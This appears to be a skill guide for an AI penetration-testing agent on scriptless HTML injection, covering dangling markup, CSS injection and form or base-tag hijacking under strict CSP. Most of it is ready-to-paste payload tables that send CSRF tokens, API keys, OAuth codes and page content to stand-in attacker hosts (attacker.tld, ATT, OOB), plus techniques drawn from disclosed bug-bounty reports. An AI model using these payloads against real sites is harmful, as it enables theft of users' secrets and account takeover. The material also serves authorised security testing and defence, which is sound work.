---
name: dangling_markup
description: Scriptless HTML injection — dangling markup, CSS injection and form/base hijacking to exfiltrate CSRF tokens, secrets and page content when CSP or filters stop JavaScript
---

# Dangling Markup and Scriptless Injection

When you can inject HTML but not run script (strict CSP, sanitizer that strips
event handlers, `<script>` filtered), the injection is still exploitable: an
unclosed attribute or tag swallows the page content after it and sends it to
your server. The usual targets are CSRF tokens, OAuth codes, API keys, emails
and one-time links rendered **below** your injection point.

## Attack surface

- Reflected or stored HTML injection where XSS is blocked: CSP `script-src 'self'`/nonce-based, DOMPurify with default config, HTML email templates, Markdown renderers allowing raw HTML.
- Pages that render secrets after the injection point: account settings (CSRF tokens, API keys), OAuth consent pages, password-reset pages, invoice pages, admin views.
- Emails: injected markup in a notification email that is opened by the victim (dangling `<img src=` leaks the rest of the email).

## Detection — probe and signal

| Probe | Signal |
|---|---|
| `<b>bz</b>` | rendered bold → HTML injection exists |
| `"><img src=x onerror=alert(1)>` blocked by CSP (console shows CSP violation) | XSS not possible → try scriptless |
| `<img src='https://<interactsh>/?` (no closing quote) | callback whose query string contains the HTML that followed the injection (tokens, emails) |
| `<meta http-equiv="refresh" content='0;url=https://attacker.tld/?` | browser navigates, leaking following content (CSP does not govern navigation: `navigate-to` was never shipped, so meta refresh works under any `script-src`) |
| `<form action=https://attacker.tld/>` injected **before** an existing form's fields (or `<button form=x formaction=...>`) | victim's submit (with auto-filled passwords / CSRF tokens) goes to you |
| `<base href="https://attacker.tld/">` | relative scripts/forms/links load from you → script execution via relative `<script src>` even under `'self'`-less CSP misconfig, or form hijack |
| `<textarea>` / `<plaintext>` / `<!--` opened and never closed | page content captured inside an element you submit via an injected form |
| `<style>@import url(//attacker.tld/x.css)</style>` or `<link rel=stylesheet>` | CSS loads → CSS injection: attribute-selector exfiltration of token values character by character (`input[name=csrf][value^="a"]{background:url(//attacker/a)}`) |
| `<iframe name='` (dangling `name`) | the following content becomes `window.name` of the frame; navigate it to your origin and read `window.name` |

Browser constraints:
- Chrome blocks dangling `<img src>` URLs containing both a raw newline and `<` (dangling-markup mitigation). Use attributes whose captured content has no newline, `<a href>` + click, `<meta refresh>`, `<form>`, `<base target>`/`window.name` tricks, or exfil via CSS instead.
- `<base target='` dangling: sets the link target to the remaining page text; any link the victim clicks opens a window named with that text — readable from your page via `window.name`.

## Exfiltration recipes

| Goal | Payload (inject before the secret) |
|---|---|
| Leak token in an `<input value>` below | `<img src='https://ATT/?` |
| Leak via navigation (Chrome-safe) | `<meta http-equiv=refresh content='0; url=https://ATT/?` |
| Hijack existing form | `<form action=https://ATT/ method=post>` placed before the real form's inputs |
| CSS char-by-char (token in attribute) | generate rules `input[value^="<known><c>"]{background:url(https://ATT/?p=<known><c>)}` for each `c`; iterate via `@import` chaining (sequential import trick) |
| window.name | `<a href=https://ATT/read target='` + victim click, or `<iframe src=https://ATT/ name='` |

Reference: `search_payload_reference(query="dangling markup", topic="xss")` and
`search_payload_reference(query="css injection exfiltrate", topic="css_injection")`.

## Proof standard

- Show XSS is blocked (CSP header or sanitizer behaviour), then the injected payload and your listener receiving **the victim account's secret** (CSRF token, API key) when the victim (your second account) loads the page.
- Then use the leaked value (CSRF token → state change on the victim; API key → authenticated call) to show impact.

## Tells from disclosed reports

- **Look for an allowlisted analytics host in `img-src`.** If CSP blocks `img-src *` but allows `www.google-analytics.com`, an unclosed `<img src='https://www.google-analytics.com/collect?v=1&tid=<your property>&t=event&ec=email&ea=` writes the following page HTML into your own GA event log, so the CSP does not stop the leak (HackerOne #199779, Liberapay #360864). Same trick with any allowed host where you control the account that receives the query string.
- **The closing quote has to exist later in the page.** HackerOne's own pages did not entity-encode `'` in user text, so an injection in the report summary plus a later user comment containing `'` made `<meta http-equiv="refresh" content='0; url=https://OOB/log?text=` swallow the thread in between (#110578, $500). Before claiming dangling markup, show the page really contains a matching quote after your injection.
- **Meta refresh or a plain `<a>` is the CSP-proof carrier.** On Firefox Accounts (strict CSP, no script) the paid reflected injection was `flowId="><meta http-equiv=refresh content="1; http://example.com">` for redirect and an injected `<h1><a href=...>` lure for UI redressing ($1,000, #1880896).
- **A surviving `<base href>` is a script path even without `<script>`.** GitLab's sanitizer let `<base href=https://attacker>` through (smuggled via a `data-sourcepos` attribute breakout); relative `/assets/webpack/*.chunk.js` then loaded from the attacker (#1481207). Check `base-uri` in the CSP and look at which relative scripts the page loads in the network log.
- **CSS injection exfiltrates tokens without script.** `?bgcolor=}*{background:red` broke out of an inline `<style>` on an embed page and attribute selectors (`input[name=csrfmiddlewaretoken][value^=...]`) rebuilt the CSRF token one character at a time (Chaturbate #386334); in the H1 CTF the 2FA code was read the same way. Stored `<style>`/`style=` also works inside chat or markdown that allows it: overlay a fixed-position box, or `[data-username="x"] p{font-size:0}::after{content:...}` to rewrite another user's messages (Rocket.Chat `marked` parser #1401268, Slack custom theme `;} html{display:none;}` #679969).
- **Client-side path traversal can load your stylesheet.** `?color_scheme=/../../../api/idp/authorize/?...state=https://OOB/x.css` made the page fetch `theme.<value>.css`; the open redirect on the same origin pointed that CSS request to the attacker, and the CSS then leaked page data (Acronis #1245165). CSS requests follow redirects across origins, so any controllable stylesheet path plus an open redirect is enough.

## Anti-patterns

- Reporting HTML injection that only changes formatting.
- Payloads verified only in a browser that lacks Chrome's mitigation — state the browser and version you proved it in.
- Leaking content of your own session only; the victim must be a separate account.
